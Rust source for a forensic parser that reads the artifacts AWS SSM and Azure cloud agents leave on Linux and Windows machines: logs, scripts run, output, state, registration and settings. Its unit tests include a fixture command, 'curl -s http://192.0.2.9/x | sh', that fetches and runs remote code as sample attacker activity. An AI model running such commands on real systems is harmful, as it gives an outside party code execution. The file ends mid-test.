//! `cloud_agents`: what the cloud's own agents on a Linux machine were told
//! to do, and what they wrote while doing it. AWS's Systems Manager agent
//! (SSM) and Azure's Linux agent (`waagent`) each run commands sent from
//! the cloud's console or API (Run Command), as root, with no sign-in on
//! the machine: someone holding the cloud account can use them as a way
//! in, and they leave their scripts and output behind.
//!
//! On Windows, both agents' logs are read (`%PROGRAMDATA%\Amazon\SSM\Logs`,
//! `C:\WindowsAzure\Logs`, where the Azure agent writes its own line
//! form, one log in UTF-16, and on an Azure machine each handler's log in
//! `Plugins\<handler>\<version>`), the SSM agent's settings, and what SSM keeps
//! in `%PROGRAMDATA%\Amazon\SSM\InstanceData` as it does in
//! `/var/lib/amazon/ssm`: the commands it ran (the script is
//! `_script.ps1`; `stdoutConsole` and `stderrConsole` are given among the
//! folder's other files), its record of each document, the folder each
//! Session Manager session left, and its registration. Azure's extensions keep, in `C:\Packages\Plugins\<handler>\
//! <version>`, each run's settings (`RuntimeSettings`), report (`status`,
//! where the Custom Script Extension puts what the script printed) and the
//! scripts given (`Downloads`; Run Command's `Script_<name>_<seq>.ps1`);
//! on a machine joined to Azure Arc, each handler's log and the output
//! of the handler's own commands are in `%PROGRAMDATA%\GuestConfig\extension_logs`,
//! and Arc's agent's logs in `%PROGRAMDATA%\AzureConnectedMachineAgent\Log`.
//!
//! What is read, and the row each gives (`record`):
//!
//! - `log`: each line of the agents' logs (`/var/log/amazon/ssm`,
//!   `/var/log/waagent.log`, `/var/log/azure`), rotated and compressed
//!   ones included.
//! - `command`: each folder a command was run from, with the script the
//!   agent wrote and what it printed: SSM's
//!   `<instance>/document/orchestration/<command>/<plugin>/<step>/`
//!   (`_script.sh`, `stdout`, `stderr`), and the Azure handlers'
//!   `/var/lib/waagent/<handler>/download/[<name>/]<seq>/` (`script.sh`,
//!   `stdout`, `stderr`, and the files a Custom Script was given).
//! - `state`: SSM's record of each document it ran
//!   (`document/state/{pending,current,completed}/<command>`): its name,
//!   status, who it ran as, and each step with the commands given and
//!   their result.
//! - `session`: the files a Session Manager session left
//!   (`session/orchestration/<session>/...`), a transcript among them.
//! - `registration`: SSM's record of a machine registered by hand to an
//!   AWS account (`Vault/Store/RegistrationKey`, `registration`): the
//!   managed instance id and region. Its private key is not given; the
//!   file travels in the package when the profile collects it.
//! - `settings`: the agents' settings (`/etc/amazon/ssm`,
//!   `/etc/waagent.conf`) and each Azure handler's settings for a run
//!   (`config/<seq>.settings`); its protected settings are given as
//!   stored, encrypted to the machine's certificate.
//! - `status`: each Azure handler's report of a run (`status/<seq>.status`).
//!
//! Columns:
//!   agent               `aws_ssm` or `azure`
//!   record              as above
//!   line                a log line's number in its file
//!   timestamp           UTC epoch ms, where the time written carries its
//!                       zone (waagent's, Azure handlers', SSM's state)
//!   time_written        the time as written; SSM's logs carry no zone and
//!                       are the machine's local time
//!   level, component, message   of a log line or a status
//!   id                  the command, session or sequence number
//!   step                SSM's plugin and step folder; the Azure handler's
//!                       folder; the state folder (`completed` ...)
//!   document_name, status, run_as   of an SSM document or Azure status
//!   script, stdout, stderr      a command folder's files, as text
//!   files               the names of every file in a command folder
//!   steps               SSM's steps of a document: name, status, code,
//!                       times, commands, output
//!   content             a file read whole: JSON as an object, else text;
//!                       a command folder's other files by name
//!   text                a log line as written
//!   error               what could not be read

use std::collections::BTreeMap;
use std::io::{BufRead, BufReader};

use forensickle_core::Platform;
use serde_json::{json, Map, Value};

use crate::mac_startup::{begin, text_of};
use crate::{ParseError, Parser, SourceFile};

const FIELDS: &[&str] = &[
    "path",
    "name",
    "username",
    "user_sid",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "agent",
    "record",
    "line",
    "timestamp",
    "time_written",
    "level",
    "component",
    "message",
    "id",
    "step",
    "document_name",
    "status",
    "run_as",
    "script",
    "stdout",
    "stderr",
    "files",
    "steps",
    "content",
    "text",
    "error",
];

/// Files of a command folder read as text into `content`, up to this size.
const OTHER_FILE_LIMIT: usize = 1 << 20;

fn agent_of(path: &str) -> &'static str {
    if path.to_ascii_lowercase().contains("/amazon/") {
        "aws_ssm"
    } else {
        "azure"
    }
}

fn put(entry: &mut Map<String, Value>, key: &str, value: Value) {
    entry.insert(key.into(), value);
}

fn file_name(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

fn folder(path: &str) -> &str {
    path.rsplit_once('/').map_or("", |(dir, _)| dir)
}

fn is_log(path: &str) -> bool {
    path.starts_with("/var/log/")
        || path.contains("/Amazon/SSM/Logs/")
        || path.contains("/WindowsAzure/Logs/")
        || path.contains("/AzureConnectedMachineAgent/Log/")
        || (path.contains("/GuestConfig/extension_logs/") && path.ends_with(".log"))
}

/// What an extension printed on an Arc machine, kept as a pair of files
/// in `GuestConfig\extension_logs\<handler>`:
/// `<id>_cmd_execution_<seq>_<n>_stdout.txt` and `..._stderr.txt`. The
/// pair's common start, or None.
fn execution_output(path: &str) -> Option<&str> {
    if !path.contains("/GuestConfig/extension_logs/") || !path.contains("_cmd_execution_") {
        return None;
    }
    path.strip_suffix("_stdout.txt")
        .or_else(|| path.strip_suffix("_stderr.txt"))
}

/// The folder a command's files are grouped by. A Run Command script on
/// Windows is put straight in the handler's `Downloads` folder, one file
/// for each command, and is a command of its own.
fn command_key(path: &str) -> &str {
    if let Some(stem) = execution_output(path) {
        return stem;
    }
    let dir = folder(path);
    if dir.ends_with("/Downloads") && path.contains("/Packages/Plugins/") {
        return path;
    }
    dir
}

/// A Windows extension's handler and version, from
/// `C:\Packages\Plugins\<handler>\<version>\...`: `<handler>/<version>`.
fn windows_handler(path: &str) -> Option<String> {
    let (_, after) = path.split_once("/Packages/Plugins/")?;
    let mut parts = after.split('/');
    let (handler, version) = (parts.next()?, parts.next()?);
    Some(format!("{handler}/{version}"))
}

/// The Windows Azure agent's lines: `[00000006] 2026-12-29T00:12:35.898Z
/// [INFO]  message` (thread, time, level), or, in its monitoring log,
/// `[00006116:00006048, 2026/12/29, 00:12:33.771, INFO ]  message`
/// (process and thread, local date and time, level). False for any
/// other line.
fn azure_windows_line(entry: &mut Map<String, Value>, text: &str) -> bool {
    let Some(inner) = text.strip_prefix('[') else {
        return false;
    };
    let Some((head, rest)) = inner.split_once(']') else {
        return false;
    };
    let rest = rest.trim_start();
    // An extension's record of the commands it ran
    // (`Plugins\<handler>\<version>\CommandExecution.log`):
    // `[2026-12-29T13:31:44.123Z] Executing: ...`.
    if head.len() > 10 && head.as_bytes()[4] == b'-' && head.as_bytes()[10] == b'T' {
        if crate::ai_tools::written_time(head).is_some() {
            when(entry, head);
            put(entry, "message", json!(rest));
            return true;
        }
    }
    if !head.is_empty() && head.bytes().all(|b| b.is_ascii_digit()) {
        let (time, after) = rest.split_once(' ').unwrap_or((rest, ""));
        if crate::ai_tools::written_time(time).is_none() {
            return false;
        }
        when(entry, time);
        put(entry, "component", json!(head));
        let after = after.trim_start();
        let after = match after
            .strip_prefix('[')
            .and_then(|level| level.split_once(']'))
        {
            Some((level, message)) => {
                put(entry, "level", json!(level.trim()));
                message
            }
            None => after,
        };
        put(entry, "message", json!(after.trim_start()));
        return true;
    }
    // An extension handler's: `[6048+00000001] [12/29/2026 01:53:21.15]
    // [INFO] message`, month first, with no zone.
    if head.contains('+') && head.bytes().all(|b| b.is_ascii_digit() || b == b'+') {
        if let Some((time, after)) = rest.strip_prefix('[').and_then(|r| r.split_once(']')) {
            put(entry, "time_written", json!(time));
            put(entry, "timestamp", Value::Null);
            put(entry, "component", json!(head));
            let after = after.trim_start();
            let after = match after.strip_prefix('[').and_then(|r| r.split_once(']')) {
                Some((level, message)) => {
                    put(entry, "level", json!(level.trim()));
                    message
                }
                None => after,
            };
            put(entry, "message", json!(after.trim_start()));
            return true;
        }
    }
    let parts: Vec<&str> = head.split(", ").collect();
    if let [ids, date, clock, level] = parts[..] {
        if ids.contains(':') && date.len() == 10 && date.as_bytes()[4] == b'/' {
            when(entry, &format!("{date} {clock}"));
            put(entry, "component", json!(ids));
            put(entry, "level", json!(level.trim()));
            put(entry, "message", json!(rest));
            return true;
        }
    }
    false
}

fn is_command_file(path: &str) -> bool {
    path.contains("/document/orchestration/")
        || (path.starts_with("/var/lib/waagent/") && path.contains("/download/"))
        || (path.contains("/Packages/Plugins/") && path.contains("/Downloads/"))
        || execution_output(path).is_some()
}

/// A time as written, given in UTC where it carries its zone.
fn when(entry: &mut Map<String, Value>, written: &str) {
    put(entry, "time_written", json!(written));
    let shaped = written.replacen('/', "-", 2);
    put(
        entry,
        "timestamp",
        json!(crate::ai_tools::written_time(&shaped)),
    );
}

fn json_or_text(source: &SourceFile) -> Result<Value, ParseError> {
    let text = text_of(source)?;
    // An extension's status on Windows starts with a byte-order mark.
    let text = text
        .strip_prefix('\u{feff}')
        .map(str::to_string)
        .unwrap_or(text);
    Ok(serde_json::from_str::<Value>(&text).unwrap_or(Value::String(text)))
}

/// A log line: `time=... rest` (Azure's handlers), `2026-12-23
/// 10:00:00.0001 LEVEL [component] message` (SSM), or
/// `2026-12-23T10:00:00.000000Z LEVEL Process Thread message` (waagent).
/// A line with no time at its start (a continued message) is all message.
fn log_line(entry: &mut Map<String, Value>, text: &str, waagent: bool) {
    if azure_windows_line(entry, text) {
        return;
    }
    if let Some(rest) = text.strip_prefix("time=") {
        let (time, rest) = rest.split_once(' ').unwrap_or((rest, ""));
        when(entry, time.trim_matches('"'));
        if let Some(level) = rest.split(' ').find_map(|pair| pair.strip_prefix("level=")) {
            put(entry, "level", json!(level.trim_matches('"')));
        }
        put(entry, "message", json!(rest));
        return;
    }
    let bytes = text.as_bytes();
    let dated = bytes.len() >= 19
        && bytes[..4].iter().all(u8::is_ascii_digit)
        && matches!(bytes[4], b'-' | b'/')
        && bytes[7] == bytes[4];
    if !dated {
        put(entry, "message", json!(text));
        return;
    }
    let mut words = text.splitn(2, ' ');
    let first = words.next().unwrap_or("");
    let mut rest = words.next().unwrap_or("");
    let time = if bytes[10] == b'T' {
        first.to_string()
    } else {
        let (clock, after) = rest.split_once(' ').unwrap_or((rest, ""));
        rest = after;
        format!("{first} {clock}")
    };
    when(entry, &time);
    let (word, after) = rest.split_once(' ').unwrap_or((rest, ""));
    if !word.is_empty() && word.chars().all(|c| c.is_ascii_uppercase()) {
        put(entry, "level", json!(word));
        rest = after;
    }
    if waagent {
        let mut parts = rest.splitn(3, ' ');
        let (process, thread) = (parts.next().unwrap_or(""), parts.next().unwrap_or(""));
        put(
            entry,
            "component",
            json!(format!("{process} {thread}").trim()),
        );
        rest = parts.next().unwrap_or("");
    } else {
        let mut component = String::new();
        while let Some(inner) = rest.strip_prefix('[') {
            let Some(close) = inner.find(']') else {
                break;
            };
            if !component.is_empty() {
                component.push(' ');
            }
            component.push_str(&rest[..close + 2]);
            rest = inner[close + 1..].trim_start();
        }
        if !component.is_empty() {
            put(entry, "component", json!(component));
        }
    }
    put(entry, "message", json!(rest));
}

/// One row for each folder a command ran in.
fn command(sources: &[&SourceFile]) -> Map<String, Value> {
    const SCRIPTS: [&str; 3] = ["_script.sh", "script.sh", "_script.ps1"];
    // Run Command on Windows: `Script_<name>_<seq>.ps1`.
    let is_script = |name: &str| {
        SCRIPTS.contains(&name) || (name.starts_with("Script_") && name.ends_with(".ps1"))
    };
    let primary = sources
        .iter()
        .find(|s| is_script(file_name(&s.original_path)))
        .or_else(|| {
            sources.iter().find(|s| {
                let name = file_name(&s.original_path);
                name == "stdout" || name.ends_with("_stdout.txt")
            })
        })
        .unwrap_or(&sources[0]);
    let path = &primary.original_path;
    let mut entry = begin(primary, FIELDS);
    let agent = agent_of(path);
    put(&mut entry, "agent", json!(agent));
    put(&mut entry, "record", json!("command"));
    let dir = folder(path);
    if let Some((_, after)) = dir.split_once("/document/orchestration/") {
        let (id, step) = after.split_once('/').unwrap_or((after, ""));
        put(&mut entry, "id", json!(id));
        put(
            &mut entry,
            "step",
            json!((!step.is_empty()).then_some(step)),
        );
    } else if let Some((before, after)) = dir.split_once("/download/") {
        put(&mut entry, "id", json!(after));
        put(&mut entry, "step", json!(file_name(before)));
    } else if let Some(stem) = execution_output(path) {
        let name = file_name(stem);
        let seq = name
            .split_once("_cmd_execution_")
            .map(|(_, after)| after.rsplit_once('_').map_or(after, |(seq, _)| seq));
        put(&mut entry, "id", json!(seq));
        put(&mut entry, "step", json!(file_name(dir)));
    } else if let Some(handler) = windows_handler(path) {
        let id = match dir.split_once("/Downloads/") {
            Some((_, seq)) => seq.to_string(),
            None => file_name(path)
                .trim_start_matches("Script_")
                .trim_end_matches(".ps1")
                .to_string(),
        };
        put(&mut entry, "id", json!(id));
        put(&mut entry, "step", json!(handler));
    }
    let mut errors = Vec::new();
    let mut others = Map::new();
    let mut names = Vec::new();
    for source in sources {
        let name = file_name(&source.original_path);
        names.push(name.to_string());
        let key = match name {
            "stdout" | "stderr" => name,
            _ if name.ends_with("_stdout.txt") => "stdout",
            _ if name.ends_with("_stderr.txt") => "stderr",
            _ if is_script(name) => "script",
            _ => "",
        };
        let read = || -> Result<Option<String>, ParseError> {
            let bytes = crate::lnk::bytes_of(source)?;
            if key.is_empty() && bytes.len() > OTHER_FILE_LIMIT {
                return Ok(None);
            }
            // SSM writes a PowerShell script with a byte-order mark.
            let bytes = bytes.strip_prefix(b"\xef\xbb\xbf").unwrap_or(&bytes);
            Ok(Some(String::from_utf8_lossy(bytes).into_owned()))
        };
        match read() {
            Ok(Some(text)) if key.is_empty() => {
                others.insert(name.to_string(), json!(text));
            }
            Ok(Some(text)) => put(&mut entry, key, json!(text)),
            Ok(None) => {}
            Err(why) => errors.push(format!("{name}: {why}")),
        }
    }
    put(&mut entry, "files", json!(names));
    if !others.is_empty() {
        put(&mut entry, "content", Value::Object(others));
    }
    if !errors.is_empty() {
        put(&mut entry, "error", json!(errors.join("; ")));
    }
    entry
}

fn text_at<'a>(value: &'a Value, keys: &[&str]) -> Option<&'a str> {
    let mut at = value;
    for key in keys {
        at = at.get(key)?;
    }
    at.as_str().filter(|text| !text.is_empty())
}

/// SSM's record of a document it ran.
fn state(entry: &mut Map<String, Value>, value: &Value) {
    let info = &value["DocumentInformation"];
    let id = text_at(info, &["CommandID"])
        .or_else(|| text_at(info, &["DocumentID"]))
        .or_else(|| text_at(info, &["AssociationID"]));
    put(entry, "id", json!(id));
    put(
        entry,
        "document_name",
        json!(text_at(info, &["DocumentName"])),
    );
    put(entry, "status", json!(text_at(info, &["DocumentStatus"])));
    let run_as = text_at(info, &["RunAsUser"]).or_else(|| text_at(info, &["SessionOwner"]));
    put(entry, "run_as", json!(run_as));
    if let Some(created) = text_at(info, &["CreatedDate"]) {
        when(entry, created);
    }
    let steps: Vec<Value> = value["InstancePluginsInformation"]
        .as_array()
        .map(|plugins| {
            plugins
                .iter()
                .map(|plugin| {
                    let result = &plugin["Result"];
                    let properties = &plugin["Configuration"]["Properties"];
                    let commands = match properties {
                        Value::Array(items) => {
                            Value::Array(items.iter().map(|i| i["runCommand"].clone()).collect())
                        }
                        other => other.get("runCommand").cloned().unwrap_or(Value::Null),
                    };
                    json!({
                        "name": plugin["Name"],
                        "id": plugin["Id"],
                        "status": result["status"],
                        "code": result["code"],
                        "start": result["startDateTime"],
                        "end": result["endDateTime"],
                        "commands": commands,
                        "output": result["output"],
                        "stdout": result["standardOutput"],
                        "stderr": result["standardError"],
                        "error": result["error"],
                    })
                })
                .collect()
        })
        .unwrap_or_default();
    put(entry, "steps", json!(steps));
}

/// An Azure handler's report of a run: `[{"status": {...},
/// "timestampUTC": ...}]`.
fn azure_status(entry: &mut Map<String, Value>, value: &Value) {
    let first = value.get(0).unwrap_or(value);
    if let Some(time) = text_at(first, &["timestampUTC"]) {
        when(entry, time);
    }
    let status = &first["status"];
    put(entry, "status", json!(text_at(status, &["status"])));
    put(entry, "component", json!(text_at(status, &["operation"])));
    put(
        entry,
        "message",
        json!(text_at(status, &["formattedMessage", "message"])),
    );
    // The Custom Script Extension on Windows reports what the script
    // printed as sub-statuses named StdOut and StdErr.
    for sub in status["substatus"].as_array().into_iter().flatten() {
        let field = match text_at(sub, &["name"]) {
            Some(name) if name.eq_ignore_ascii_case("stdout") => "stdout",
            Some(name) if name.eq_ignore_ascii_case("stderr") => "stderr",
            _ => continue,
        };
        put(
            entry,
            field,
            json!(text_at(sub, &["formattedMessage", "message"])),
        );
    }
}

/// The private key in SSM's registration is left out.
fn without_private_key(value: &mut Value) {
    if let Value::Object(map) = value {
        map.retain(|key, _| !key.eq_ignore_ascii_case("privatekey"));
    }
}

/// SSM's registration: `/var/lib/amazon/ssm/registration`, on Windows
/// `%PROGRAMDATA%\Amazon\SSM\InstanceData\registration`.
fn registration_file(path: &str) -> bool {
    let path = path.to_ascii_lowercase();
    path.ends_with("/amazon/ssm/registration")
        || path.ends_with("/amazon/ssm/instancedata/registration")
}

fn one_file(source: &SourceFile) -> (&'static str, Map<String, Value>) {
    let path = source.original_path.as_str();
    let mut entry = begin(source, FIELDS);
    put(&mut entry, "agent", json!(agent_of(path)));
    let name = file_name(path);
    let record = if path.contains("/session/orchestration/") {
        "session"
    } else if path.contains("/document/state/") {
        "state"
    } else if path.contains("/Vault/Store/") || registration_file(path) {
        "registration"
    } else if name.ends_with(".status") {
        "status"
    } else {
        "settings"
    };
    put(&mut entry, "record", json!(record));
    let mut content = match json_or_text(source) {
        Ok(content) => content,
        Err(why) => {
            put(&mut entry, "error", json!(why.to_string()));
            return (record, entry);
        }
    };
    match record {
        "session" => {
            if let Some((_, after)) = path.split_once("/session/orchestration/") {
                let (id, step) = after.split_once('/').unwrap_or((after, ""));
                put(&mut entry, "id", json!(id));
                put(&mut entry, "step", json!(folder(step)));
            }
        }
        "state" => {
            let dir = folder(path);
            put(&mut entry, "step", json!(file_name(dir)));
            if content.is_object() {
                state(&mut entry, &content);
            } else {
                put(&mut entry, "error", json!("the state is not JSON"));
            }
        }
        "registration" => {
            without_private_key(&mut content);
            let id = ["instanceID", "ManagedInstanceID"]
                .iter()
                .find_map(|key| text_at(&content, &[key]))
                .map(str::to_string);
            put(&mut entry, "id", json!(id));
            put(&mut entry, "step", json!(name));
        }
        "status" => {
            put(&mut entry, "id", json!(name.trim_end_matches(".status")));
            let handler = windows_handler(path)
                .unwrap_or_else(|| file_name(folder(folder(path))).to_string());
            put(&mut entry, "step", json!(handler));
            azure_status(&mut entry, &content);
        }
        _ => {
            if let Some(seq) = name.strip_suffix(".settings") {
                put(&mut entry, "id", json!(seq));
                let handler = windows_handler(path)
                    .unwrap_or_else(|| file_name(folder(folder(path))).to_string());
                put(&mut entry, "step", json!(handler));
            }
        }
    }
    put(&mut entry, "content", content);
    (record, entry)
}

pub struct CloudAgents;

impl Parser for CloudAgents {
    fn artifact_id(&self) -> &'static str {
        "cloud_agents"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux, Platform::Windows]
    }

    fn fields(&self) -> &'static [&'static str] {
        FIELDS
    }

    fn streamed(&self) -> bool {
        true
    }

    /// A command's script and output are separate files, given as one row.
    fn together(&self) -> bool {
        true
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        self.parse_each(sources, &mut |entry| {
            entries.push(entry);
            Ok(())
        })?;
        Ok(entries)
    }

    fn parse_each(
        &self,
        sources: &[SourceFile],
        sink: &mut dyn FnMut(Value) -> Result<(), ParseError>,
    ) -> Result<Value, ParseError> {
        crate::drive_paths::with_slashes_each(sources, &[], sink, read_each)
    }
}

fn read_each(
    sources: &[SourceFile],
    sink: &mut dyn FnMut(Value) -> Result<(), ParseError>,
) -> Result<Value, ParseError> {
    let mut folders: BTreeMap<&str, Vec<&SourceFile>> = BTreeMap::new();
    let mut counts: BTreeMap<&str, u64> = BTreeMap::new();
    for source in sources {
        let path = source.original_path.as_str();
        if is_log(path) {
            continue;
        }
        if is_command_file(path) {
            folders.entry(command_key(path)).or_default().push(source);
            continue;
        }
        let (record, entry) = one_file(source);
        *counts.entry(record).or_default() += 1;
        sink(Value::Object(entry))?;
    }
    for files in folders.values() {
        *counts.entry("command").or_default() += 1;
        sink(Value::Object(command(files)))?;
    }
    for source in sources.iter().filter(|s| is_log(&s.original_path)) {
        let path = &source.original_path;
        let agent = agent_of(path);
        let waagent = file_name(path).starts_with("waagent.log");
        let failed = |why: String| {
            let mut entry = begin(source, FIELDS);
            put(&mut entry, "agent", json!(agent));
            put(&mut entry, "record", json!("log"));
            put(&mut entry, "error", json!(why));
            entry
        };
        let opened = match source.open() {
            Ok(opened) => opened,
            Err(why) => {
                sink(Value::Object(failed(why.to_string())))?;
                continue;
            }
        };
        let mut reader = BufReader::new(opened);
        let gzip = reader
            .fill_buf()
            .map(|head| head.starts_with(&[0x1f, 0x8b]))
            .unwrap_or(false);
        let utf16 = reader
            .fill_buf()
            .map(|head| head.starts_with(&[0xff, 0xfe]))
            .unwrap_or(false);
        let mut reader: Box<dyn BufRead> = if gzip {
            Box::new(BufReader::new(flate2::read::MultiGzDecoder::new(reader)))
        } else if utf16 {
            // The Azure agent's monitoring log is UTF-16: made UTF-8
            // whole, so that its lines can be split.
            let mut wide = Vec::new();
            if let Err(why) = std::io::Read::read_to_end(&mut reader, &mut wide) {
                sink(Value::Object(failed(why.to_string())))?;
                continue;
            }
            let units: Vec<u16> = wide[2..]
                .chunks_exact(2)
                .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
                .collect();
            Box::new(std::io::Cursor::new(
                String::from_utf16_lossy(&units).into_bytes(),
            ))
        } else {
            Box::new(reader)
        };
        let mut raw = Vec::new();
        let mut number = 0u64;
        loop {
            raw.clear();
            match reader.read_until(b'\n', &mut raw) {
                Ok(0) => break,
                Ok(_) => {}
                Err(why) => {
                    sink(Value::Object(failed(why.to_string())))?;
                    break;
                }
            }
            number += 1;
            let text = String::from_utf8_lossy(&raw);
            let text = text.trim_end_matches(['\n', '\r']);
            if text.trim().is_empty() {
                continue;
            }
            *counts.entry("log").or_default() += 1;
            let mut entry = begin(source, FIELDS);
            put(&mut entry, "agent", json!(agent));
            put(&mut entry, "record", json!("log"));
            put(&mut entry, "line", json!(number));
            put(&mut entry, "text", json!(text));
            log_line(&mut entry, text, waagent);
            sink(Value::Object(entry))?;
        }
    }
    Ok(json!(counts))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn source(path: &str, text: &str) -> SourceFile {
        SourceFile::from_bytes(path, text.as_bytes().to_vec())
    }

    fn read(sources: &[SourceFile]) -> Vec<Value> {
        let entries = CloudAgents.parse(sources).unwrap();
        crate::assert_declared_fields("cloud_agents", FIELDS, &entries);
        entries
    }

    const SSM: &str = "/var/lib/amazon/ssm/i-0lab/document";

    #[test]
    fn ssm_commands_state_registration_and_logs() {
        let run = format!("{SSM}/orchestration/0b1c-lab/awsrunShellScript/0.awsrunShellScript");
        let entries = read(&[
            source(&format!("{run}/_script.sh"), "id\ncurl -s http://192.0.2.9/x | sh\n"),
            source(&format!("{run}/stdout"), "uid=0(root) gid=0(root)\n"),
            source(&format!("{run}/stderr"), ""),
            source(
                &format!("{SSM}/state/completed/0b1c-lab"),
                r#"{"DocumentInformation":{"CommandID":"0b1c-lab","DocumentName":"AWS-RunShellScript","DocumentStatus":"Success","CreatedDate":"2026-12-23T15:00:00.000Z","RunAsUser":""},
                    "InstancePluginsInformation":[{"Name":"aws:runShellScript","Id":"0.aws:runShellScript",
                    "Configuration":{"Properties":{"id":"0.aws:runShellScript","runCommand":["id","curl -s http://192.0.2.9/x | sh"]}},
                    "Result":{"status":"Success","code":0,"output":"uid=0(root)","startDateTime":"2026-12-23T15:00:01Z"}}]}"#,
            ),
            source(
                "/var/lib/amazon/ssm/Vault/Store/RegistrationKey",
                r#"{"instanceID":"mi-0lab","region":"us-east-1","privateKey":"MADE-UP-KEY","privateKeyType":"Rsa"}"#,
            ),
            source(
                "/var/lib/amazon/ssm/i-0lab/session/orchestration/ada-0lab/Standard_Stream/ipcTempFile.log",
                "$ whoami\nssm-user\n",
            ),
            source(
                "/var/log/amazon/ssm/amazon-ssm-agent.log",
                "2026-12-23 10:00:00.0074 INFO [ssm-agent-worker] [MessageService] Sending reply\n\
2026-12-23 10:00:01 ERROR [NewEC2Identity @ ec2_identity.go.337] [EC2Identity] Failed\n\
  a continued line\n",
            ),
        ]);
        let command = entries.iter().find(|e| e["record"] == "command").unwrap();
        assert_eq!(command["agent"], "aws_ssm");
        assert_eq!(command["id"], "0b1c-lab");
        assert_eq!(command["step"], "awsrunShellScript/0.awsrunShellScript");
        assert_eq!(command["name"], "_script.sh");
        assert!(command["script"].as_str().unwrap().contains("192.0.2.9"));
        assert_eq!(command["stdout"], "uid=0(root) gid=0(root)\n");
        assert_eq!(command["stderr"], "");
        assert_eq!(command["files"].as_array().unwrap().len(), 3);
        let state = entries.iter().find(|e| e["record"] == "state").unwrap();
        assert_eq!(state["id"], "0b1c-lab");
        assert_eq!(state["step"], "completed");
        assert_eq!(state["document_name"], "AWS-RunShellScript");
        assert_eq!(state["status"], "Success");
        assert_eq!(state["run_as"], Value::Null);
        assert_eq!(state["timestamp"], 1798038000000i64);
        assert_eq!(
            state["steps"][0]["commands"][1],
            "curl -s http://192.0.2.9/x | sh"
        );
        assert_eq!(state["steps"][0]["code"], 0);
        let registration = entries
            .iter()
            .find(|e| e["record"] == "registration")
            .unwrap();
        assert_eq!(registration["id"], "mi-0lab");
        assert_eq!(registration["content"]["region"], "us-east-1");
        assert!(registration["content"].get("privateKey").is_none());
        assert_eq!(registration["content"]["privateKeyType"], "Rsa");
        let session = entries.iter().find(|e| e["record"] == "session").unwrap();
        assert_eq!(session["id"], "ada-0lab");
        assert_eq!(session["step"], "Standard_Stream");
        assert_eq!(session["content"], "$ whoami\nssm-user\n");
        let logs: Vec<&Value> = entries.iter().filter(|e| e["record"] == "log").collect();
        assert_eq!(logs.len(), 3);
        assert_eq!(logs[0]["time_written"], "2026-12-23 10:00:00.0074");
        assert_eq!(logs[0]["timestamp"], Value::Null);
        assert_eq!(logs[0]["level"], "INFO");
        assert_eq!(logs[0]["component"], "[ssm-agent-worker] [MessageService]");
        assert_eq!(logs[0]["message"], "Sending reply");
        assert_eq!(logs[1]["level"], "ERROR");
        assert_eq!(logs[1]["message"], "Failed");
        assert_eq!(logs[2]["message"], "a continued line");
        assert_eq!(logs[2]["line"], 3);
    }

    #[test]
    fn azure_runs_settings_status_and_logs() {
        let entries = read(&[
            source(
                "/var/lib/waagent/run-command-handler/download/labRun/0/script.sh",
                "#!/bin/sh\nid\n",
            ),
            source(
                "/var/lib/waagent/run-command-handler/download/labRun/0/stdout",
                "uid=0(root)\n",
            ),
            source("/var/lib/waagent/custom-script/download/1/tool.py", "print('x')\n"),
            source("/var/lib/waagent/custom-script/download/1/stdout", "x\n"),
            source(
                "/var/lib/waagent/Microsoft.CPlat.Core.RunCommandHandlerLinux-1.3.2/config/0.settings",
                r#"{"runtimeSettings":[{"handlerSettings":{"publicSettings":{"source":{"script":"id"}},"protectedSettings":"MIIB-made-up"}}]}"#,
            ),
            source(
                "/var/lib/waagent/Microsoft.CPlat.Core.RunCommandHandlerLinux-1.3.2/status/0.status",
                r#"[{"version":"1.0","timestampUTC":"2026-12-23T15:00:02Z","status":{"operation":"Enable","status":"success","formattedMessage":{"lang":"en","message":"Execution completed"}}}]"#,
            ),
            source(
                "/var/log/waagent.log",
                "2026-12-23T15:00:00.123456Z INFO ExtHandler ExtHandler Processing extension\n",
            ),
            source(
                "/var/log/azure/run-command-handler/handler.log",
                "time=2026-12-23T15:00:01Z version=1.3.2 operation=enable seq=0 event=start\n",
            ),
        ]);
        let commands: Vec<&Value> = entries
            .iter()
            .filter(|e| e["record"] == "command")
            .collect();
        assert_eq!(commands.len(), 2);
        let custom = commands
            .iter()
            .find(|e| e["step"] == "custom-script")
            .unwrap();
        assert_eq!(custom["id"], "1");
        assert_eq!(custom["agent"], "azure");
        assert_eq!(custom["name"], "stdout");
        assert_eq!(custom["content"]["tool.py"], "print('x')\n");
        let run = commands
            .iter()
            .find(|e| e["step"] == "run-command-handler")
            .unwrap();
        assert_eq!(run["id"], "labRun/0");
        assert_eq!(run["script"], "#!/bin/sh\nid\n");
        assert_eq!(run["stdout"], "uid=0(root)\n");
        let settings = entries.iter().find(|e| e["record"] == "settings").unwrap();
        assert_eq!(settings["id"], "0");
        assert_eq!(
            settings["step"],
            "Microsoft.CPlat.Core.RunCommandHandlerLinux-1.3.2"
        );
        assert_eq!(
            settings["content"]["runtimeSettings"][0]["handlerSettings"]["publicSettings"]
                ["source"]["script"],
            "id"
        );
        let status = entries.iter().find(|e| e["record"] == "status").unwrap();
        assert_eq!(status["status"], "success");
        assert_eq!(status["component"], "Enable");
        assert_eq!(status["message"], "Execution completed");
        assert_eq!(status["timestamp"], 1798038002000i64);
        let logs: Vec<&Value> = entries.iter().filter(|e| e["record"] == "log").collect();
        assert_eq!(logs[0]["timestamp"], 1798038000123i64);
        assert_eq!(logs[0]["level"], "INFO");
        assert_eq!(logs[0]["component"], "ExtHandler ExtHandler");
        assert_eq!(logs[0]["message"], "Processing extension");
        assert_eq!(logs[1]["timestamp"], 1798038001000i64);
        assert_eq!(
            logs[1]["message"],
            "version=1.3.2 operation=enable seq=0 event=start"
        );
    }

    #[test]
    fn the_agents_logs_where_windows_keeps_them() {
        let wide: Vec<u8> = [0xff, 0xfe]
            .into_iter()
            .chain(
                "[00001111:00002222, 2026/12/29, 00:12:33.771, INFO ]  Starting lab monitor\r\n"
                    .encode_utf16()
                    .flat_map(u16::to_le_bytes),
            )
            .collect();
        let entries = read(&[
            source(
                r"C:\ProgramData\Amazon\SSM\Logs\amazon-ssm-agent.log",
                "2026-12-29 00:11:50.5379 INFO Starting up windows agent\r\n",
            ),
